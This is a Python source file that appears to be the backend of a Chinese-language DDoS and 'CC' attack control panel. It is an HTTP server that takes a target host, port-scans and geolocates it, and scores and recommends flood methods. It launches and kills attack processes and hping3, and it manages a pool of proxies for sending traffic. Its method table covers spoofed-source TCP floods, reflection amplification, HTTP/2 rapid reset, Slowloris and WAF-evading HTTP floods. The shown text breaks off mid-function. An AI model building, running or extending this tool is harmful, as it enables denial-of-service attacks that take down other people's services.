# -*- coding: utf-8 -*-
"""DDoS+CC 控制台后端：HTTP 面板 + 扫描/探测/启停/地理态势接口。"""
import concurrent.futures
import json
import os
import re
import subprocess
import sys
import threading
import time

from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

import scanner
STATIC = os.path.join(os.path.dirname(os.path.abspath(__file__)), "static")
STATE_FILE = os.path.join(ROOT, ".state.json")
PORT = int(os.environ.get("WEB_PORT", "8899"))

STATE = {
    "target": "", "scan_ports": [], "attack_ports": [], "fingerprints": {},
    "methods": [], "running": False, "started": 0, "probe": {},
    "vital": {}, "geo": {}, "localgeo": {}, "proxygeo": {},
    "scan_time": 0, "scan_progress": 0, "scan_bg": False, "scan_ip": "",
    "scan_status": "idle", "recommend": {},
}
LOCK = threading.Lock()

METHODS = [
    {"id": "syn", "proxy": False, "proxy_note": "L4 原始包，靠 hping3 伪造源 IP，不需要代理池", "cn": "SYN 洪泛", "name": "SYN Flood", "short": "SYN", "layer": "L4", "cat": "ddos",
     "desc": "伪造源 IP 的 TCP SYN 洪泛，耗尽 SYN 队列，适合任意开放 TCP 端口。"},
    {"id": "udp", "proxy": False, "proxy_note": "L4 原始包，直接 UDP 洪泛，不需要代理池", "cn": "UDP 洪泛", "name": "UDP Flood", "short": "UDP", "layer": "L4", "cat": "ddos",
     "desc": "UDP 随机载荷洪泛，打带宽与协议栈，适合 DNS/NTP/游戏端口。"},
    {"id": "ack", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "ACK 洪泛", "name": "ACK Flood", "short": "ACK", "layer": "L4", "cat": "ddos",
     "desc": "伪造源 ACK 包洪泛，打防火墙状态表/连接追踪，对过网关目标有效。"},
    {"id": "rst", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "RST 洪泛", "name": "RST Flood", "short": "RST", "layer": "L4", "cat": "ddos",
     "desc": "伪造 RST 包冲击目标连接，扰乱已建连接，适合 22/80/443。"},
    {"id": "fin", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "FIN 洪泛", "name": "FIN Flood", "short": "FIN", "layer": "L4", "cat": "ddos",
     "desc": "伪造 FIN 包洪泛，打防火墙/IDS 对连接关闭状态的处理逻辑。"},
    {"id": "psh", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "PSH 洪泛", "name": "PSH Flood", "short": "PSH", "layer": "L4", "cat": "ddos",
     "desc": "伪造 PSH 包洪泛，迫使目标频繁处理推送数据，消耗 CPU。"},
    {"id": "null", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "NULL 洪泛", "name": "NULL Flood", "short": "NULL", "layer": "L4", "cat": "ddos",
     "desc": "无任何标志位的 NULL 包洪泛，绕过部分防火墙规则匹配。"},
    {"id": "xmas", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "XMAS 洪泛", "name": "XMAS Flood", "short": "XMAS", "layer": "L4", "cat": "ddos",
     "desc": "FIN+PSH+URG 全标志位 XMAS 包洪泛，打 IDS 规则引擎。"},
    {"id": "synack", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "SYN-ACK 洪泛", "name": "SYN-ACK Flood", "short": "SYNA", "layer": "L4", "cat": "ddos",
     "desc": "伪造 SYN-ACK 包洪泛，打防火墙状态机，绕过 SYN 检测。"},
    {"id": "slow", "proxy": True, "proxy_note": "TCP 连接占位，可走代理池发起连接（推荐）", "cn": "慢速连接", "name": "Slowloris", "short": "SLOW", "layer": "L4", "cat": "ddos",
     "desc": "慢速连接占位：握手后不发包，占满连接槽，专治 22/80/443。"},
    {"id": "amp", "proxy": False, "proxy_note": "反射放大用伪造源，不需要代理池", "cn": "反射放大", "name": "反射放大", "short": "AMP", "layer": "L4", "cat": "ddos",
     "desc": "用 DNS/NTP/memcached 反射器把小请求放大成百倍回包。"},
    {"id": "udpfrag", "proxy": False, "proxy_note": "L4 原始包，不需要代理池", "cn": "UDP 分片", "name": "UDP Fragment", "short": "UFRG", "layer": "L4", "cat": "ddos",
     "desc": "UDP 分片洪泛，打目标分片重组缓冲区，绕过部分深度检测。"},
    {"id": "h2", "proxy": False, "proxy_note": "TLS 直连目标 443 做 HTTP/2 重置，不走代理池", "cn": "HTTP/2 重置", "name": "HTTP/2 Reset", "short": "H2", "layer": "L7", "cat": "ddos",
     "desc": "HTTP/2 快速重置流，打爆反代网关流表，仅 443 TLS 有效。"},
    {"id": "slowpost", "proxy": True, "proxy_note": "HTTP 慢速 POST，走代理池", "cn": "慢速 POST", "name": "Slow POST", "short": "POST", "layer": "L7", "cat": "ddos",
     "desc": "慢速 POST 洪泛：声明大 Content-Length 后一点点发，占满后端工作线程。"},
    {"id": "httpflood", "proxy": True, "proxy_note": "HTTP 洪水，走代理池（池非空时 100% 代理）", "cn": "HTTP 洪水", "name": "HTTP Flood", "short": "HTTP", "layer": "L7", "cat": "ddos",
     "desc": "HTTP 洪水：大量 GET/POST 请求直打 80/443/8000/8080，绕过缓存打后端。"},
    {"id": "slowread", "proxy": True, "proxy_note": "HTTP 慢速读取，走代理池", "cn": "慢速读取", "name": "Slow Read", "short": "SREAD", "layer": "L7", "cat": "ddos",
     "desc": "慢速读取：建立连接后极慢地读响应，让服务器发送缓冲一直占满。"},
    {"id": "range", "proxy": True, "proxy_note": "HTTP Range 放大，走代理池", "cn": "Range 放大", "name": "Range Header", "short": "RNG", "layer": "L7", "cat": "ddos",
     "desc": "重复 Range 头请求，放大响应体积，打目标带宽与后端拼装 CPU。"},
    {"id": "cch", "proxy": True, "proxy_note": "CC 基础，走代理池（池非空时 100% 代理）", "cn": "CC 基础", "name": "CC 基础", "short": "CC", "layer": "L7", "cat": "cc",
     "desc": "应用层 CC：随机路径 + 随机参数 + no-cache，绕过 CDN 缓存直打源站动态接口。"},
    {"id": "ccpost", "proxy": True, "proxy_note": "CC POST，走代理池", "cn": "CC POST", "name": "CC POST", "short": "CCP", "layer": "L7", "cat": "cc",
     "desc": "CC POST：伪造登录/搜索表单大量 POST，触发数据库查询，打后端 CPU。"},
    {"id": "ccslow", "proxy": True, "proxy_note": "CC 慢速，走代理池", "cn": "CC 慢速", "name": "CC Slow", "short": "CCS", "layer": "L7", "cat": "cc",
     "desc": "慢速 CC：请求后保持连接极慢读取，占满反代连接池。"},
    {"id": "ccua", "proxy": True, "proxy_note": "CC UA 轮换，走代理池", "cn": "CC UA 轮换", "name": "CC UA 轮换", "short": "CCU", "layer": "L7", "cat": "cc",
     "desc": "CC + UA/Referer 轮换，绕过 WAF 的 UA 频次限制，持续打动态接口。"},
    {"id": "ccjson", "proxy": True, "proxy_note": "CC JSON，走代理池", "cn": "CC JSON", "name": "CC JSON", "short": "CCJ", "layer": "L7", "cat": "cc",
     "desc": "CC JSON：POST application/json 触发 API 解析与后端计算。"},
    {"id": "cchead", "proxy": True, "proxy_note": "CC 大包头，走代理池", "cn": "CC 大包头", "name": "CC Header", "short": "CCH", "layer": "L7", "cat": "cc",
     "desc": "CC 大包头：超长 Cookie/Referer/X-Forwarded-For，打 WAF 解析与日志。"},
]
VALID_METHODS = {m["id"] for m in METHODS}
HOST_RE = re.compile(r"[A-Za-z0-9.\-]{1,253}")
COMMON_PORTS = [21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 993, 995, 3306,
                3389, 5432, 6379, 8080, 8443]


# ---------------- 状态持久化 ----------------
def load_state():
    try:
        with open(STATE_FILE) as f:
            d = json.load(f)
    except Exception:
        return
    STATE["scan_status"] = "idle"
    for k in ("target", "attack_ports", "methods", "scan_ports", "fingerprints", "scan_time"):
        if k in d:
            STATE[k] = d[k]
    if d.get("scan_ports"):
        STATE["scan_progress"] = 100
        STATE["scan_status"] = "done"


def save_state():
    data = {k: STATE.get(k) for k in ("target", "attack_ports", "methods", "scan_ports",
                                      "fingerprints", "scan_time")}
    try:
        with open(STATE_FILE, "w") as f:
            json.dump(data, f)
    except Exception:
        pass


# ---------------- 网络探测 ----------------
def _get(url, timeout=8, data=None):
    import urllib.request
    try:
        req = urllib.request.Request(url, data=json.dumps(data).encode() if data is not None else None)
        if data is not None:
            req.add_header("Content-Type", "application/json")
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read().decode(errors="ignore")
    except Exception:
        return ""




def local_geo():
    ip = ""
    for src in ("http://ifconfig.me/ip", "http://icanhazip.com", "https://ipinfo.io/ip"):
        t = _get(src, 6).strip().split()
        if t and "." in t[0]:
            ip = t[0]
            break
    if not ip:
        return {}
    try:
        d = json.loads(_get(f"http://ip-api.com/json/{ip}?fields=status,country,city,lat,lon,isp,query", 8))
        if d.get("status") == "success":
            d["local"] = True
            return friendly_geo(d)
    except Exception:
        pass
    return {"local": True, "query": ip}


def geo_lookup(host):
    try:
        d = json.loads(_get(
            f"http://ip-api.com/json/{host}?fields=status,country,countryCode,regionName,city,lat,lon,isp,org,as,query", 8))
        if d.get("status") == "success":
            return friendly_geo(d)
    except Exception:
        pass
    return {}


# 常用国家/地区中文名（ip-api 返回英文）
CN_COUNTRY = {
    "China": "中国", "Hong Kong": "中国香港", "Taiwan": "中国台湾", "Macao": "中国澳门",
    "United States": "美国", "Japan": "日本", "South Korea": "韩国", "North Korea": "朝鲜",
    "Russia": "俄罗斯", "Germany": "德国", "France": "法国", "United Kingdom": "英国",
    "Netherlands": "荷兰", "Italy": "意大利", "Spain": "西班牙", "Portugal": "葡萄牙",
    "Sweden": "瑞典", "Norway": "挪威", "Finland": "芬兰", "Denmark": "丹麦",
    "Poland": "波兰", "Czechia": "捷克", "Austria": "奥地利", "Switzerland": "瑞士",
    "Belgium": "比利时", "Ireland": "爱尔兰", "Greece": "希腊", "Turkey": "土耳其",
    "Ukraine": "乌克兰", "Romania": "罗马尼亚", "Hungary": "匈牙利", "Bulgaria": "保加利亚",
    "Canada": "加拿大", "Mexico": "墨西哥", "Brazil": "巴西", "Argentina": "阿根廷",
    "Chile": "智利", "Colombia": "哥伦比亚", "Peru": "秘鲁", "Venezuela": "委内瑞拉",
    "India": "印度", "Indonesia": "印度尼西亚", "Malaysia": "马来西亚", "Singapore": "新加坡",
    "Thailand": "泰国", "Vietnam": "越南", "Philippines": "菲律宾", "Pakistan": "巴基斯坦",
    "Bangladesh": "孟加拉国", "Iran": "伊朗", "Iraq": "伊拉克", "Saudi Arabia": "沙特阿拉伯",
    "Israel": "以色列", "Kazakhstan": "哈萨克斯坦", "Australia": "澳大利亚", "New Zealand": "新西兰",
    "Egypt": "埃及", "South Africa": "南非", "Nigeria": "尼日利亚", "Morocco": "摩洛哥",
    "Kenya": "肯尼亚", "Ethiopia": "埃塞俄比亚", "Algeria": "阿尔及利亚", "Tunisia": "突尼斯",
    "United Arab Emirates": "阿联酋", "Qatar": "卡塔尔", "Kuwait": "科威特", "Jordan": "约旦",
    "Lebanon": "黎巴嫩", "Syria": "叙利亚", "Afghanistan": "阿富汗", "Nepal": "尼泊尔",
    "Sri Lanka": "斯里兰卡", "Myanmar": "缅甸", "Cambodia": "柬埔寨", "Laos": "老挝",
    "Mongolia": "蒙古", "Uzbekistan": "乌兹别克斯坦", "Azerbaijan": "阿塞拜疆",
    "Georgia": "格鲁吉亚", "Armenia": "亚美尼亚", "Belarus": "白俄罗斯", "Moldova": "摩尔多瓦",
    "Lithuania": "立陶宛", "Latvia": "拉脱维亚", "Estonia": "爱沙尼亚", "Slovakia": "斯洛伐克",
    "Slovenia": "斯洛文尼亚", "Croatia": "克罗地亚", "Serbia": "塞尔维亚", "Bosnia and Herzegovina": "波黑",
    "Albania": "阿尔巴尼亚", "Macedonia": "北马其顿", "Montenegro": "黑山", "Cyprus": "塞浦路斯",
    "Malta": "马耳他", "Iceland": "冰岛", "Luxembourg": "卢森堡", "Panama": "巴拿马",
    "Costa Rica": "哥斯达黎加", "Guatemala": "危地马拉", "Ecuador": "厄瓜多尔", "Bolivia": "玻利维亚",
    "Paraguay": "巴拉圭", "Uruguay": "乌拉圭", "Cuba": "古巴", "Dominican Republic": "多米尼加",
}
CN_CITY = {
    "Beijing": "北京", "Shanghai": "上海", "Guangzhou": "广州", "Shenzhen": "深圳",
    "Hangzhou": "杭州", "Chengdu": "成都", "Nanjing": "南京", "Wuhan": "武汉",
    "Xi'an": "西安", "Tianjin": "天津", "Chongqing": "重庆", "Suzhou": "苏州",
    "Hong Kong": "香港", "Taipei": "台北", "Taichung": "台中", "Kaohsiung": "高雄",
    "Tokyo": "东京", "Osaka": "大阪", "Seoul": "首尔", "Busan": "釜山",
    "Singapore": "新加坡", "Bangkok": "曼谷", "Kuala Lumpur": "吉隆坡", "Jakarta": "雅加达",
    "Manila": "马尼拉", "Hanoi": "河内", "Ho Chi Minh City": "胡志明市", "Mumbai": "孟买",
    "New Delhi": "新德里", "Hyderabad": "海得拉巴", "Chennai": "金奈", "Kolkata": "加尔各答",
    "Dubai": "迪拜", "Abu Dhabi": "阿布扎比", "Istanbul": "伊斯坦布尔", "Moscow": "莫斯科",
    "Saint Petersburg": "圣彼得堡", "Kiev": "基辅", "Warsaw": "华沙", "Prague": "布拉格",
    "Vienna": "维也纳", "Berlin": "柏林", "Frankfurt am Main": "法兰克福", "Munich": "慕尼黑",
    "Hamburg": "汉堡", "London": "伦敦", "Manchester": "曼彻斯特", "Dublin": "都柏林",
    "Paris": "巴黎", "Marseille": "马赛", "Amsterdam": "阿姆斯特丹", "Rotterdam": "鹿特丹",
    "Brussels": "布鲁塞尔", "Zurich": "苏黎世", "Geneva": "日内瓦", "Madrid": "马德里",
    "Barcelona": "巴塞罗那", "Lisbon": "里斯本", "Rome": "罗马", "Milan": "米兰",
    "Athens": "雅典", "Stockholm": "斯德哥尔摩", "Oslo": "奥斯陆", "Helsinki": "赫尔辛基",
    "Copenhagen": "哥本哈根", "Tallinn": "塔林", "Riga": "里加", "Vilnius": "维尔纽斯",
    "New York": "纽约", "Los Angeles": "洛杉矶", "Chicago": "芝加哥", "Dallas": "达拉斯",
    "Houston": "休斯顿", "Miami": "迈阿密", "Atlanta": "亚特兰大", "Seattle": "西雅图",
    "San Francisco": "旧金山", "San Jose": "圣何塞", "Boston": "波士顿", "Washington": "华盛顿",
    "Philadelphia": "费城", "Denver": "丹佛", "Phoenix": "凤凰城", "Ashburn": "阿什本",
    "Toronto": "多伦多", "Vancouver": "温哥华", "Montreal": "蒙特利尔", "Ottawa": "渥太华",
    "Mexico City": "墨西哥城", "Sao Paulo": "圣保罗", "Rio de Janeiro": "里约热内卢",
    "Buenos Aires": "布宜诺斯艾利斯", "Santiago": "圣地亚哥", "Bogota": "波哥大",
    "Lima": "利马", "Sydney": "悉尼", "Melbourne": "墨尔本", "Brisbane": "布里斯班",
    "Perth": "珀斯", "Auckland": "奥克兰", "Johannesburg": "约翰内斯堡", "Cape Town": "开普敦",
    "Cairo": "开罗", "Lagos": "拉各斯", "Nairobi": "内罗毕", "Casablanca": "卡萨布兰卡",
}


def friendly_geo(d):
    """把 ip-api 的英文 country/city 转成中文（找不到就保留原文）"""
    if not isinstance(d, dict):
        return d
    c = d.get("country")
    if c in CN_COUNTRY:
        d["country_cn"] = CN_COUNTRY[c]
    ci = d.get("city")
    if ci in CN_CITY:
        d["city_cn"] = CN_CITY[ci]
    return d


def proxy_geo_sample(n=800):
    """从代理池抽样地理信息（默认 400 个，尽量覆盖整池），缓存 10 分钟。"""
    cache = STATE.get("proxygeo") or {}
    if cache.get("list") and time.time() - cache.get("ts", 0) < 600:
        return cache
    try:
        with open(os.path.join(ROOT, "proxy_pool.txt")) as f:
            pool = [l.strip() for l in f if l.strip()]
    except Exception:
        pool = []
    if not pool:
        return {"ts": int(time.time()), "list": []}
    import random
    ips = list({p.split(":")[0] for p in random.sample(pool, min(len(pool), n * 3))})[:n]
    out = []
    for i in range(0, len(ips), 100):
        try:
            arr = json.loads(_get("http://ip-api.com/batch", 15, data=ips[i:i + 100]))
        except Exception:
            continue
        if isinstance(arr, list):
            for d in arr:
                if d.get("status") == "success":
                    out.append(friendly_geo({"query": d.get("query"), "city": d.get("city"),
                                             "country": d.get("country"), "lat": d.get("lat"),
                                             "lon": d.get("lon")}))
    STATE["proxygeo"] = {"ts": int(time.time()), "list": out}
    return STATE["proxygeo"]


def vital_probe(host):
    t0 = time.time()
    alive, code = False, None
    r = subprocess.run(["ping", "-c", "1", "-W", "2", host], capture_output=True, text=True)
    ping_ok = "1 received" in r.stdout or "1 packets received" in r.stdout
    for u in (f"https://{host}/", f"http://{host}/"):
        pr = subprocess.run(["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code}",
                             "--max-time", "4", u], capture_output=True, text=True)
        c = pr.stdout.strip()
        if c and c != "000":
            code, alive = c, True
            break
    return {"alive": alive, "ping": ping_ok, "http": code,
            "latency": int((time.time() - t0) * 1000), "ts": int(time.time())}


# ---------------- 端口扫描 ----------------
scan_thread = None


def _set_progress(p):
    STATE["scan_progress"] = max(0, min(100, int(p)))


def do_scan_job(host):
    try:
        STATE["scan_status"] = "scanning"
        _set_progress(2)
        res = scanner.scan(host, progress=_set_progress)
        if not res.get("ok"):
            STATE["scan_status"] = "error"
            STATE["scan_status_msg"] = res.get("msg", "扫描失败")
            _set_progress(100)
            return
        STATE["scan_ip"] = res["ip"]
        STATE["scan_ports"] = [o["port"] for o in res["open"]]
        STATE["fingerprints"] = {str(o["port"]): o["fp"] for o in res["open"]}
        STATE["scan_time"] = int(time.time())
        STATE["attack_ports"] = [p for p in STATE["attack_ports"] if p in STATE["scan_ports"]]
        STATE["scan_status"] = "done"
        refresh_recommend()
        save_state()
    except Exception as e:
        STATE["scan_status"] = "error"
        STATE["scan_status_msg"] = str(e)[:120]
    finally:
        STATE["scan_progress"] = 100
        STATE["scan_bg"] = False


def start_scan(host):
    global scan_thread
    if scan_thread and scan_thread.is_alive():
        return {"ok": False, "msg": "已有扫描在进行"}
    STATE["scan_ports"] = []
    STATE["fingerprints"] = {}
    STATE["scan_time"] = 0
    STATE["attack_ports"] = []
    STATE["probe"] = {}
    STATE["scan_status"] = "scanning"
    STATE["scan_bg"] = True
    _set_progress(1)
    scan_thread = threading.Thread(target=do_scan_job, args=(host,), daemon=True)
    scan_thread.start()
    return {"ok": True, "msg": f"scanning {host}"}


def probe_target():
    t = STATE["target"]
    ip = STATE.get("scan_ip") or scanner._resolve(t)
    ports = STATE.get("scan_ports") or COMMON_PORTS
    result, lock = {}, threading.Lock()

    def chk(p):
        fp = scanner.probe(ip, p)
        if fp:
            with lock:
                result[str(p)] = fp

    with concurrent.futures.ThreadPoolExecutor(max_workers=30) as ex:
        list(ex.map(chk, ports))
    STATE["probe"] = result


# ---------------- 攻击启停 ----------------
def _attack_alive():
    for pid in subprocess.run(["pgrep", "-f", "attack_runner.py"], capture_output=True, text=True).stdout.split():
        try:
            comm = open(f"/proc/{pid}/comm").read().strip()
        except Exception:
            continue
        if comm == "python3":
            return True
    return False


def start_attack():
    with LOCK:
        if _attack_alive():
            return {"ok": False, "msg": "already running"}
        if not STATE["target"]:
            return {"ok": False, "msg": "no target"}
        if not STATE["methods"]:
            return {"ok": False, "msg": "choose at least one method"}
        ports = STATE["attack_ports"] or STATE["scan_ports"]
        if not ports:
            return {"ok": False, "msg": "scan ports first"}
        env = dict(os.environ)
        with open(os.path.join(ROOT, "attacks.log"), "a") as log:
            subprocess.Popen(["python3", os.path.join(ROOT, "attack_runner.py"),
                              STATE["target"], "0", ",".join(map(str, ports)),
                              ",".join(STATE["methods"])],
                             cwd=ROOT, stdout=log, stderr=log, start_new_session=True, env=env)
        STATE["running"] = True
        STATE["started"] = int(time.time())
        return {"ok": True, "msg": "attack started", "ports": ",".join(map(str, ports))}


def _kill_matching(pattern, need=()):
    """只杀 命令行包含 pattern 且命令名在 need 内的进程，避免误杀测试 shell。"""
    me = os.getpid()
    for pid in subprocess.run(["pgrep", "-f", pattern], capture_output=True, text=True).stdout.split():
        pid = int(pid)
        if pid in (me, os.getppid()):
            continue
        try:
            with open(f"/proc/{pid}/cmdline", "rb") as f:
                cmd = f.read().replace(b"\0", b" ").decode(errors="ignore")
            comm = open(f"/proc/{pid}/comm").read().strip()
        except Exception:
            continue
        if comm in need and pattern in cmd:
            try:
                os.kill(pid, 9)
            except Exception:
                pass


def stop_attack():
    _kill_matching("attack_runner.py", need=("python3",))
    _kill_matching("hping3", need=("hping3",))
    with LOCK:
        STATE["running"] = False
    return {"ok": True, "msg": "attack stopped"}


def _tail(path, n=5):
    try:
        lines = open(path).read().splitlines()
        return "\n".join(lines[-n:])
    except Exception:
        return ""


def proxy_count():
    try:
        with open(os.path.join(ROOT, "proxy_pool.txt")) as f:
            return sum(1 for l in f if l.strip())
    except Exception:
        return 0


# ---------------- 攻击方式自动推荐 ----------------
def _port_kind(port, fp=""):
    f = (fp or "").lower()
    if "ssh" in f or port == 22:
        return "ssh"
    if "tls" in f or port in (443, 8443):
        return "tls"
    if "http" in f or port in (80, 8080, 8000, 8008, 8888, 9000, 9090, 3000, 5000):
        return "http"
    if port == 53:
        return "dns"
    if port == 123:
        return "ntp"
    if port == 6379:
        return "redis"
    if port == 3306:
        return "mysql"
    if port == 5432:
        return "pgsql"
    if port == 11211:
        return "memcached"
    return "other"


def recommend_methods(ports, fingerprints):
    """按真实开放端口 + 服务指纹 + 本机能力，给目标打分推荐最合适的攻击方式。"""
    scores = {}
    why = {}

    def add(mid, n, reason):
        if n > scores.get(mid, 0):
            scores[mid] = n
            why[mid] = reason

    fps = fingerprints or {}
    kinds = {}
    for p in ports or []:
        p = int(p)
        fp = (fps.get(str(p)) or "").lower()
        k = _port_kind(p, fp)
        kinds.setdefault(k, []).append(p)

    # 按端口类型打分
    if kinds.get("tls"):
        add("h2", 95, "443 TLS 端口：HTTP/2 快速重置打反代流表最狠")
        add("httpflood", 84, "HTTPS 端口可打 HTTP 洪水")
        add("cch", 80, "TLS 端口可跑 CC 随机路径")
        add("slowpost", 66, "TLS 端口可慢速 POST 占线程")
        add("range", 58, "TLS 端口可 Range 放大")
    if kinds.get("http"):
        add("httpflood", 90, "开放 HTTP 端口：HTTP 洪水直打后端")
        add("cch", 88, "HTTP 端口可 CC 随机路径绕缓存")
        add("ccpost", 80, "HTTP 端口可 POST 表单打数据库")
        add("ccua", 76, "HTTP 端口可 UA/Referer 轮换绕 WAF")
        add("ccjson", 74, "HTTP 端口可 JSON 接口打计算")
        add("cchead", 70, "HTTP 端口可大包头打 WAF 解析")
        add("slowpost", 68, "HTTP 端口可慢速 POST")
        add("slowread", 62, "HTTP 端口可慢速读取")
        add("range", 60, "HTTP 端口可 Range 放大")
    if kinds.get("ssh"):
        add("slow", 64, "22 端口：Slowloris 占连接")
        add("syn", 58, "22 端口可 SYN 洪泛")
        add("rst", 46, "22 端口可 RST 洪泛")
    if kinds.get("dns") or kinds.get("ntp") or kinds.get("memcached"):
        add("amp", 88, "有 DNS/NTP/memcached：反射放大收益高")
    if any(k in kinds for k in ("redis", "mysql", "pgsql")):
        add("udp", 60, "有数据库端口：UDP 洪泛打协议栈")
    if kinds.get("other"):
        add("syn", 52, "其它 TCP 端口：SYN 洪泛打连接队列")
        add("udp", 44, "其它端口可试 UDP 洪泛")

    # 兜底
    if not scores or max(scores.values()) < 40:
        add("syn", 72, "通用 TCP 端口：SYN 洪泛")
        add("udp", 56, "通用 UDP 洪泛")
        add("httpflood", 50, "若为 HTTP 服务可试 HTTP 洪水")

    ranked = sorted(scores.items(), key=lambda x: -x[1])
    top = [m for m, _ in ranked[:3]]
    cn = {m["id"]: m.get("cn", m["name"]) for m in METHODS}
    reasons = [f"{cn.get(m, m)}（{why.get(m, '')}）" for m in top]
    proxy_ok = {m["id"]: bool(m.get("proxy")) for m in METHODS}
    return {"methods": top, "reason": "；".join(reasons), "scores": dict(ranked),
            "proxy": {m: proxy_ok.get(m, False) for m in top}}


def refresh_recommend():
    r = recommend_methods(STATE.get("scan_ports") or [], STATE.get("fingerprints") or {})
    STATE["recommend"] = r
    return r


def start_pool_clean():
    def _job():
        try:
            subprocess.run(["python3", os.path.join(ROOT, "pool_clean.py")],
                           cwd=ROOT, stdout=open(os.path.join(ROOT, "proxy_clean.log"), "a"),
                           stderr=subprocess.STDOUT, timeout=900)
        except Exception:
            pass
    threading.Thread(target=_job, daemon=True).start()


def start_proxy_fetch():
    """手动抓取代理池：拉全部源 → 逐条真实可用性验证 → 只把可用的写进池。"""
    try:
        with open(os.path.join(ROOT, "proxy_fetch.log"), "w") as f:
            f.write(f"[fetch] start {time.strftime('%F %T')}\n")
    except Exception:
        pass

    def _job():
        try:
            subprocess.run(["python3", os.path.join(ROOT, "proxy_pool.py"), "600"],
                           cwd=ROOT, stdout=open(os.path.join(ROOT, "proxy_fetch.log"), "a"),
                           stderr=subprocess.STDOUT, timeout=1800)
        except Exception:
            pass
    threading.Thread(target=_job, daemon=True).start()


# ---------------- 状态快照 ----------------
def snapshot():
    live = _attack_alive()
    STATE["running"] = live
    if live and not STATE.get("started"):
        STATE["started"] = int(time.time())
    return {
        "proxy_count": proxy_count(),
        "target": STATE["target"], "scan_ports": STATE["scan_ports"],
        "attack_ports": STATE["attack_ports"], "fingerprints": STATE["fingerprints"],
        "methods": STATE["methods"], "running": live,
        "uptime": int(time.time() - STATE["started"]) if live and STATE["started"] else 0,
        "probe": STATE["probe"], "scan_time": STATE["scan_time"],
        "scan_progress": STATE.get("scan_progress", 0),
        "scan_status": STATE.get("scan_status", "idle"),
        "scan_status_msg": STATE.get("scan_status_msg", ""),
        "scan_ip": STATE.get("scan_ip", ""),
        "vital": STATE.get("vital", {}), "geo": STATE.get("geo", {}),
        "localgeo": STATE.get("localgeo", {}),
        "recommend": STATE.get("recommend", {}),
    }


class H(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _send(self, body, ctype, code=200, cache="no-store"):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Cache-Control", cache)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _json(self, obj, code=200):
        self._send(json.dumps(obj, ensure_ascii=False).encode(), "application/json; charset=utf-8", code)

    def _host(self, qs):
        h = (qs.get("host") or [""])[0].strip() or STATE["target"]
        return h if HOST_RE.fullmatch(h or "") else ""

    def do_GET(self):
        u = urlparse(self.path)
        p, qs = u.path, parse_qs(u.query)
        if p.startswith("/static/"):
            rel = p[len("/static/"):]
            f = os.path.realpath(os.path.join(STATIC, rel))
            if not f.startswith(os.path.realpath(STATIC) + os.sep) or not os.path.isfile(f):
                return self._send(b"not found", "text/plain", 404)
            ct = {"json": "application/json", "html": "text/html; charset=utf-8"}.get(
                rel.rsplit(".", 1)[-1], "application/octet-stream")
            return self._send(open(f, "rb").read(), ct, 200, "public, max-age=86400")
        if p in ("/", "/index.html"):
            return self._send(open(os.path.join(STATIC, "index.html"), "rb").read(),
                              "text/html; charset=utf-8")
        if p == "/api/status":
            return self._json(snapshot())
        if p == "/api/methods":
            return self._json(METHODS)
        if p == "/api/proxygeo":
            return self._json(proxy_geo_sample())
        if p == "/api/localgeo":
            if not STATE.get("localgeo") or not STATE["localgeo"].get("lat"):
                STATE["localgeo"] = local_geo()
            return self._json(STATE.get("localgeo", {}))
        if p == "/api/geo":
            h = self._host(qs)
            if h and STATE.get("geo", {}).get("query") != h:
                STATE["geo"] = geo_lookup(h)
            return self._json(STATE.get("geo", {}))
        if p == "/api/vital":
            h = self._host(qs)
            if h:
                STATE["vital"] = vital_probe(h)
            return self._json(STATE.get("vital", {}))
        if p == "/api/probe":
            probe_target()
            return self._json(STATE["probe"])
        if p == "/api/proxy_clean":
            start_pool_clean()
            return self._json({"ok": True, "msg": "已开始清理代理池（后台）", "proxy_count": proxy_count()})
        if p == "/api/proxy_fetch":
            start_proxy_fetch()
            return self._json({"ok": True, "msg": "已开始抓取代理池（后台验证，只保留可用）", "proxy_count": proxy_count()})
        if p == "/api/proxy_status":
            running = False
            for pid in subprocess.run(["pgrep", "-f", "proxy_pool.py"], capture_output=True, text=True).stdout.split():
                try:
                    comm = open(f"/proc/{pid}/comm").read().strip()
                except Exception:
                    continue
                if comm == "python3":
                    running = True
                    break
            log_path = os.path.join(ROOT, "proxy_fetch.log")
            lines = []
            try:
                lines = open(log_path).read().splitlines()
            except Exception:
                pass
            return self._json({
                "running": running,
                "proxy_count": proxy_count(),
                "progress": lines[-1] if lines else "",
                "log": "\n".join(lines[-3:]),
            })
        if p == "/api/recommend":
            if not STATE.get("recommend"):
                refresh_recommend()
            return self._json(STATE["recommend"])
        if p == "/api/start":
            return self._json(start_attack())
        if p == "/api/stop":
            return self._json(stop_attack())
        self._send(b"not found", "text/plain", 404)

    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0) or 0)
        try:
            data = json.loads(self.rfile.read(n).decode() or "{}") if n else {}
        except Exception:
            data = {}
        p = urlparse(self.path).path
        if p == "/api/target":
            host = str(data.get("host", "")).strip()
            if not HOST_RE.fullmatch(host):
                return self._json({"ok": False, "msg": "invalid host"}, 400)
            if host != STATE.get("target"):
                STATE["geo"] = {}
                STATE["vital"] = {}
                for k in ("attack_ports", "scan_ports", "fingerprints", "probe"):
                    STATE[k] = {} if k == "fingerprints" else []
                STATE["scan_time"] = 0
                STATE["scan_progress"] = 0
                STATE["scan_status"] = "idle"
            STATE["target"] = host
            save_state()
            return self._json({"ok": True, "target": host})
        if p == "/api/scan":
            host = str(data.get("host", "")).strip() or STATE["target"]
            if not HOST_RE.fullmatch(host):
                return self._json({"ok": False, "msg": "invalid host"}, 400)
            STATE["target"] = host
            return self._json(start_scan(host))
        if p == "/api/ports":
            pl = [int(x) for x in str(data.get("ports", "")).split(",") if x.strip().isdigit()]
